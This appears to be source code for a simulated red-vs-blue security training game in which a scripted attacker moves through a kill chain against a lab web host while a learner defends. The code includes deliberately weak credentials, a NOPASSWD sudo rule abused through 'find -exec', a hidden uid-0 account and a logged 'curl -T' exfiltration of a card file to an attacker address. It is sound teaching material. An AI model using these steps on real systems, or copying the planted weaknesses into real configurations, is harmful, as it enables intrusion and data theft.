import { newWorld, soc, shopHost, detectors, customers, opsUser, opsSudo } from '../engine/kit.js';
import { rand } from '../engine/util.js';

/* Live red-vs-blue: a scripted attacker advances through a kill chain in real time
   while the learner defends. Each stage checks whether the defender has blocked the
   path; a well-defended host makes the attack stall and eventually fail. */
export function buildLive({ speed = 1 } = {}) {
  const w = newWorld({ speed });
  const con = soc(w);
  const web = shopHost(w, {
    name: 'web01', ips: ['10.10.10.20', '10.10.20.20'], dns: ['shop.tayri.lab'],
    users: { ...opsUser, deploy: { pass: 'dragon2025', groups: ['sudo'], gecos: 'Deploy' } },
    sudoers: [...opsSudo, 'deploy ALL=(ALL) NOPASSWD: /usr/bin/find'],
    site: { users: [{ name: 'admin', pass: 'autumn2025', role: 'admin' }], secret: 'admin' },
    conf: {},
    files: { '/srv/customers.csv': { c: 'name,email,card\nnora,nora@mail.lab,4410\nsam,sam@mail.lab,9034\n', owner: 'root', mode: 0o640 } },
  });
  detectors(w); customers(w);
  void con;
  return { w, web, entry: { host: 'soc', user: 'analyst' } };
}

const STAGES = [
  { key: 'recon', say: 'An outside host is scanning the network.', weight: 0 },
  { key: 'brute', say: 'They are guessing SSH passwords for "deploy".', weight: 1 },
  { key: 'login', say: 'They guessed the password and logged in as deploy.', weight: 2 },
  { key: 'privesc', say: 'They used a sudo mistake to become root.', weight: 3 },
  { key: 'persist', say: 'They created a hidden account called "support".', weight: 3 },
  { key: 'exfil', say: 'They are copying the customer card file off the host.', weight: 4 },
];

export class RedTeam {
  constructor(w, web, { onNarrate, onEnd, pace = 1 } = {}) {
    this.w = w; this.web = web; this.ip = '203.0.113.66'; this.stage = 0; this.onNarrate = onNarrate || (() => {}); this.onEnd = onEnd || (() => {});
    this.pace = pace; this.alive = true; this.ipChanges = 0; this.objective = false; this.rooted = false; this.narrated = {}; this.stall = 0;
  }
  blockedAtNetwork() { return this.web.fw.bans.has(this.ip) || (this.web.fw.on && this.web.fw.rules.some((r) => r.from.includes(this.ip) && (r.act === 'deny' || r.act === 'reject'))); }
  sshGuessable() { return this.web.sshConf?.passwordauthentication !== 'no' && !!this.web.users.deploy && !this.web.users.deploy.locked; }
  start() { this.loop(); this.onNarrate({ sev: 'info', text: 'Red team engaged. Watch the alerts and log search. Stop them before they reach the customer data.' }); }
  stop() { this.alive = false; }
  narrate(s, text) { if (this.narrated[s]) return; this.narrated[s] = 1; this.onNarrate({ sev: STAGES.find((x) => x.key === s)?.weight >= 3 ? 'high' : 'med', text }); }
  async loop() {
    const step = () => 2600 / this.pace + rand(0, 900);
    try {
      while (this.alive && !this.objective) {
        await this.w.sleep(step());
        if (!this.alive) return;
        if (this.w.paused) continue;
        await this.tick();
      }
    } catch (e) { if (e?.name !== 'AbortError') console.error(e); }
  }
  async tick() {
    const web = this.web, w = this.w;
    /* if the host is isolated, the attacker loses the connection entirely */
    if (web.isolated) { if (this.rooted) { this.narrate('iso', 'The attacker lost their connection — the host is isolated.'); } }
    /* network-level block: try to move address a couple of times, then give up */
    if (this.blockedAtNetwork() && !this.rooted) {
      if (this.ipChanges < 2) { this.ipChanges++; this.ip = `203.0.113.${rand(70, 240)}`; this.onNarrate({ sev: 'med', text: `Blocked. The attacker moved to a new address (${this.ip}) and is trying again.` }); this.stage = Math.min(this.stage, 1); return; }
      this.alive = false; return this.onEnd({ win: true, reason: 'The attacker was blocked at the firewall and gave up. The network held.' });
    }
    const s = STAGES[Math.min(this.stage, STAGES.length - 1)];
    switch (s.key) {
      case 'recon': {
        w.log(web, 'fw', `kernel: [UFW AUDIT] IN=eth0 SRC=${this.ip} DST=10.10.10.20 PROTO=TCP SYN probes=1000`, { ip: this.ip, type: 'scan', sev: 'low' });
        this.narrate('recon', s.say); this.stage++; break;
      }
      case 'brute': {
        for (let i = 0; i < 6; i++) web.sshAuth('deploy', { pass: 'x' + i }, this.ip);
        this.narrate('brute', s.say);
        if (!this.sshGuessable() || this.blockedAtNetwork()) { if (++this.stall > 5) { this.alive = false; return this.onEnd({ win: true, reason: this.sshGuessable() ? 'The attacker could not get past the firewall and gave up.' : 'Password login is off, so the password guessing was useless. The attacker gave up.' }); } return; }
        this.stall = 0; this.stage++; break;
      }
      case 'login': {
        if (!this.sshGuessable() || this.blockedAtNetwork()) { if (++this.stall > 5) { this.alive = false; return this.onEnd({ win: true, reason: 'The attacker lost their way in and gave up.' }); } this.stage = 1; return; }
        const a = web.sshAuth('deploy', { pass: 'dragon2025' }, this.ip);
        if (!a.ok) { this.stage = 1; return; }
        this.sessionPid = a.pid; this.rooted = false; this.narrate('login', s.say); this.stage++; break;
      }
      case 'privesc': {
        if (!web.procs.some((p) => p.pid === this.sessionPid) || web.isolated) { this.narrate('lost', 'The attacker session was cut.'); return this.lost(); }
        await w.run(web, 'deploy', 'sudo find /tmp -maxdepth 0 -exec whoami \\;');
        w.log(web, 'proc', `audit: uid change 1000 -> 0 exe=/bin/bash`, { type: 'privesc', sev: 'high', user: 'deploy', ip: this.ip });
        w.emit('priv', { host: web.name, user: 'root' }); this.rooted = true; this.narrate('privesc', s.say); this.stage++; break;
      }
      case 'persist': {
        if (web.isolated) return this.lost();
        web.addUser('support', { uid: 0 }); w.log(web, 'auth', `useradd[${rand(4000, 4999)}]: new user: name=support, uid=0`, { ip: this.ip, user: 'support', type: 'useradd', sev: 'high' });
        w.emit('user', { host: web.name, user: 'support' }); this.narrate('persist', s.say); this.stage++; break;
      }
      case 'exfil': {
        if (web.isolated) return this.lost();
        w.log(web, 'proc', `audit: EXECVE uid=0 a0="curl" a1="-T" a2="/srv/customers.csv" dest=${this.ip}:443`, { type: 'exfil', sev: 'crit', user: 'root', ip: this.ip });
        w.emit('exfil', { host: web.name, file: '/srv/customers.csv' }); this.objective = true; this.alive = false;
        return this.onEnd({ win: false, reason: 'The attacker copied the customer card file off the host. Objective reached — they win this round.' });
      }
    }
  }
  lost() { if (this.rooted && !this.web.procs.some((p) => p.pid === this.sessionPid)) { this.stage = Math.max(this.stage, 2); this.rooted = false; } }
}
